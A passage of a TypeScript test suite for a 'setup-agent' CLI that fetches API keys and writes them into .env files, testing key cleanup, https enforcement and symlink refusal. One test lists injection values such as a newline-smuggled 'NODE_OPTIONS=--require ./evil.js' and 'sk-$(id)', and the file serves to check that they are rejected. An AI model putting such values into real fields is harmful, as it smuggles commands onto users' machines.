      const hash = ask.mock.calls[0]?.[0].redeemKeyHash;
      expect(await readdir(target)).toEqual([]);
      expect(await readdir(fallback)).toEqual([`${hash}.key`]);
      const key = await readFile(join(fallback, `${hash}.key`), "utf8");
      const fetch = await redeem(
        state,
        "https://checkout.assistant-ui.com/session",
      );
      expect(fetch.mock.calls[0]?.[1]).toEqual({
        headers: { "Setup-Agent-Redeem-Key": key },
      });
      expect(await readdir(fallback)).toEqual([]);
    },
  );

  it("refuses a model question when neither directory can store its key", async () => {
    const { ask, stateHome } = await fixture();
    const fallback = await fallbackDirectory();
    await writeFile(join(stateHome, "setup-agent"), "occupied");
    await writeFile(fallback, "occupied");
    const exit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("exit");
    });
    const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
    onTestFinished(() => {
      exit.mockRestore();
      stderr.mockRestore();
    });

    await expect(
      main([
        "https://checkout.assistant-ui.com/session",
        "ask",
        "--preset",
        "llm-provider",
      ]),
    ).rejects.toThrow("exit");

    expect(ask).not.toHaveBeenCalled();
    expect(String(stderr.mock.calls[0]?.[0])).toMatch(
      /^setup-agent: could not store the model redeem key: /,
    );
  });

  it("removes a stored key when agent/ask fails", async () => {
    const { ask, stateHome } = await fixture();
    let storedKey: string | undefined;
    ask.mockImplementation(async (seed) => {
      storedKey = await readFile(
        join(stateHome, "setup-agent", `${seed.redeemKeyHash}.key`),
        "utf8",
      );
      throw new Error("ask rejected");
    });
    const exit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("exit");
    });
    const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
    onTestFinished(() => {
      exit.mockRestore();
      stderr.mockRestore();
    });
    await expect(
      main([
        "https://checkout.assistant-ui.com/session",
        "ask",
        "--preset",
        "llm-provider",
      ]),
    ).rejects.toThrow("exit");
    expect(storedKey).toMatch(/^[0-9a-f]{64}$/);
    expect(await readdir(join(stateHome, "setup-agent"))).toEqual([]);
  });

  it("pairs ask and env across a trailing slash in the endpoint", async () => {
    const { state, redeemKey, keyFile } = await setup();
    const fetch = await redeem(
      state,
      "https://checkout.assistant-ui.com/session/",
    );
    expect(fetch.mock.calls[0]?.[1]).toEqual({
      headers: { "Setup-Agent-Redeem-Key": redeemKey },
    });
    expect(await readdir(join(keyFile, ".."))).toEqual([]);
  });

  it("succeeds when the key file disappears before env cleanup", async () => {
    const { state, keyFile } = await setup();
    answerModel(state);
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => {
        await unlink(keyFile);
        return new Response("provider-key");
      }),
    );
    const directory = await mkdtemp(join(tmpdir(), "setup-agent-env-"));
    onTestFinished(() => rm(directory, { recursive: true, force: true }));
    const file = join(directory, ".env.local");
    const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
    onTestFinished(() => stderr.mockRestore());
    await main([
      "https://checkout.assistant-ui.com/session",
      "env",
      "q1",
      "OPENAI_API_KEY",
      "--file",
      file,
    ]);
    expect(await readFile(file, "utf8")).toBe("OPENAI_API_KEY=provider-key\n");
    expect(stderr).not.toHaveBeenCalled();
  });

  it("sends the stored key on env redemption and removes it after writing", async () => {
    const { state, keyFile, redeemKey } = await setup();
    state.inputs[0]!.status = "answered";
    state.inputs[0]!.answer = JSON.stringify({
      provider: "openai",
      model: "gpt-test",
    });
    const fetch = vi.fn(
      async (_input: string, _init?: RequestInit) =>
        new Response("provider-key"),
    );
    vi.stubGlobal("fetch", fetch);
    const file = join(
      await mkdtemp(join(tmpdir(), "setup-agent-env-")),
      ".env.local",
    );
    onTestFinished(() =>
      rm(join(file, ".."), { recursive: true, force: true }),
    );
    await main([
      "https://checkout.assistant-ui.com/session",
      "env",
      "q1",
      "OPENAI_API_KEY",
      "--file",
      file,
    ]);
    expect(fetch.mock.calls[0]?.[1]).toEqual({
      headers: { "Setup-Agent-Redeem-Key": redeemKey },
    });
    expect(await readFile(file, "utf8")).toBe("OPENAI_API_KEY=provider-key\n");
    expect(await readdir(join(keyFile, ".."))).toEqual([]);
  });

  it("refuses --file=<path> before taking the key", async () => {
    const { state, keyFile, redeemKey } = await setup();
    answerModel(state);
    const fetch = vi.fn(async () => new Response("provider-key"));
    vi.stubGlobal("fetch", fetch);
    const directory = await mkdtemp(join(tmpdir(), "setup-agent-env-"));
    const cwd = vi.spyOn(process, "cwd").mockReturnValue(directory);
    const exit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("exit");
    });
    const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
    onTestFinished(async () => {
      cwd.mockRestore();
      exit.mockRestore();
      stderr.mockRestore();
      await rm(directory, { recursive: true, force: true });
    });

    await expect(
      main([
        "https://checkout.assistant-ui.com/session",
        "env",
        "q1",
        "OPENAI_API_KEY",
        `--file=${join(directory, ".env")}`,
      ]),
    ).rejects.toThrow("exit");

    expect(stderr).toHaveBeenCalledWith(
      "setup-agent: --flag=value is not supported; options that take a value need a space before it\n",
    );
    expect(fetch).not.toHaveBeenCalled();
    expect(await readdir(directory)).toEqual([]);
    expect(await readFile(keyFile, "utf8")).toBe(redeemKey);
  });

  it("keeps the stored key after a forbidden redemption", async () => {
    const { state, keyFile, redeemKey } = await setup();
    state.inputs[0]!.status = "answered";
    state.inputs[0]!.answer = JSON.stringify({
      provider: "openai",
      model: "gpt-test",
    });
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => new Response(null, { status: 403 })),
    );
    const exit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("exit");
    });
    const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
    onTestFinished(() => {
      exit.mockRestore();
      stderr.mockRestore();
    });
    const file = join(
      await mkdtemp(join(tmpdir(), "setup-agent-env-")),
      ".env.local",
    );
    onTestFinished(() =>
      rm(join(file, ".."), { recursive: true, force: true }),
    );
    await expect(
      main([
        "https://checkout.assistant-ui.com/session",
        "env",
        "q1",
        "OPENAI_API_KEY",
        "--file",
        file,
      ]),
    ).rejects.toThrow("exit");
    expect(stderr).toHaveBeenCalledWith(
      expect.stringContaining('redeem key rejected for "q1"'),
    );
    expect(await readFile(keyFile, "utf8")).toBe(redeemKey);
  });

  it.each([
    "sk-1\nNODE_OPTIONS=--require ./evil.js",
    "sk-1\r\nNODE_OPTIONS=x",
    "sk 1",
    'sk-"1"',
    "sk-$(id)",
    "sk-1;id",
    "sk-1|id",
    "sk-1&id",
    "sk-1>out",
  ])(
    "refuses a deposited key that is not one API key word: %j",
    async (key) => {
      const { state } = await setup();
      answerModel(state);
      vi.stubGlobal(
        "fetch",
        vi.fn(async () => new Response(key)),
      );
      const exit = vi.spyOn(process, "exit").mockImplementation(() => {
        throw new Error("exit");
      });
      const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
      onTestFinished(() => {
        exit.mockRestore();
        stderr.mockRestore();
      });
      const directory = await mkdtemp(join(tmpdir(), "setup-agent-env-"));
      onTestFinished(() => rm(directory, { recursive: true, force: true }));
      const file = join(directory, ".env.local");
      await writeFile(file, "A=1\n");
      await expect(
        main([
          "https://checkout.assistant-ui.com/session",
          "env",
          "q1",
          "OPENAI_API_KEY",
          "--file",
          file,
        ]),
      ).rejects.toThrow("exit");
      expect(stderr).toHaveBeenCalledWith(
        expect.stringContaining("the deposited key is not a valid API key"),
      );
      expect(await readFile(file, "utf8")).toBe("A=1\n");
    },
  );

  it("never fetches the key over plain http off this machine", async () => {
    await setup();
    const fetch = vi.fn();
    vi.stubGlobal("fetch", fetch);
    const exit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("exit");
    });
    const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
    onTestFinished(() => {
      exit.mockRestore();
      stderr.mockRestore();
    });
    connectCheckoutMock.mockClear();
    await expect(
      main(["http://checkout.test/session", "env", "q1", "OPENAI_API_KEY"]),
    ).rejects.toThrow("exit");
    expect(stderr).toHaveBeenCalledWith(
      expect.stringContaining("must use https"),
    );
    expect(connectCheckoutMock).not.toHaveBeenCalled();
    expect(fetch).not.toHaveBeenCalled();
  });

  it("fetches the key over http on localhost", async () => {
    const { state } = await setup();
    const fetch = await redeem(state, "http://localhost:18892/checkout/s");
    expect(fetch.mock.calls[0]?.[0]).toBe(
      "http://localhost:18892/checkout/s/secret/q1?setup=setup-a",
    );
  });

  it.skipIf(process.platform === "win32")(
    "refuses a symbolic link for the stored key",
    async () => {
      const { state, keyFile } = await setup();
      state.inputs[0]!.status = "answered";
      state.inputs[0]!.answer = JSON.stringify({
        provider: "openai",
        model: "gpt-test",
      });
      const target = join(keyFile, "..", "other-key");
      await writeFile(target, "other-value");
      await unlink(keyFile);
      await symlink(target, keyFile);
      const fetch = vi.fn();
      vi.stubGlobal("fetch", fetch);
      const exit = vi.spyOn(process, "exit").mockImplementation(() => {
        throw new Error("exit");
      });
      const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
      onTestFinished(() => {
        exit.mockRestore();
        stderr.mockRestore();
      });
      await expect(
        main([
          "https://checkout.assistant-ui.com/session",
          "env",
          "q1",
          "OPENAI_API_KEY",
        ]),
      ).rejects.toThrow("exit");
      expect(fetch).not.toHaveBeenCalled();
      expect(await readFile(target, "utf8")).toBe("other-value");
    },
  );
});

describe("answer", () => {
  it("answers an input for the user from the agent's side", async () => {
    const state: Checkout.State = {
      ...initialCheckoutState(),
      id: "setup-a",
      createdAt: 1,
      status: "planning",
      inputs: [
        {
          id: "q1",
          phase: "planning",
          kind: "text",
          prompt: "Where?",
          optional: false,
          status: "open",
          createdAt: 2,
        },
      ],
    };
    const answer = vi.fn(async () => {});
    connectCheckoutMock.mockResolvedValue({
      state,
      commands: { "checkout/answer": answer },
      dispose: vi.fn(),
    } as unknown as Awaited<ReturnType<typeof connectCheckout>>);
    const stdout = vi.spyOn(process.stdout, "write").mockReturnValue(true);
    onTestFinished(() => {
      stdout.mockRestore();
      connectCheckoutMock.mockReset();
    });
    await main([
      "https://checkout.assistant-ui.com/session",
      "answer",
      "q1",
      "apps/web",
      "--note",
      "said in chat",
    ]);
    expect(answer).toHaveBeenCalledWith({
      inputId: "q1",
      answer: "apps/web",
      note: "said in chat",
    });
    expect(stdout).toHaveBeenCalledWith(
      `${JSON.stringify({ ok: true, id: "q1", status: "answered" })}\n`,
    );
  });
});

describe("help", () => {
  it("documents answer in the help", () => {
    expect(HELP).toContain("answer <input-id> <answer>");
    expect(HELP).toContain("--setup-app-url");
  });
});
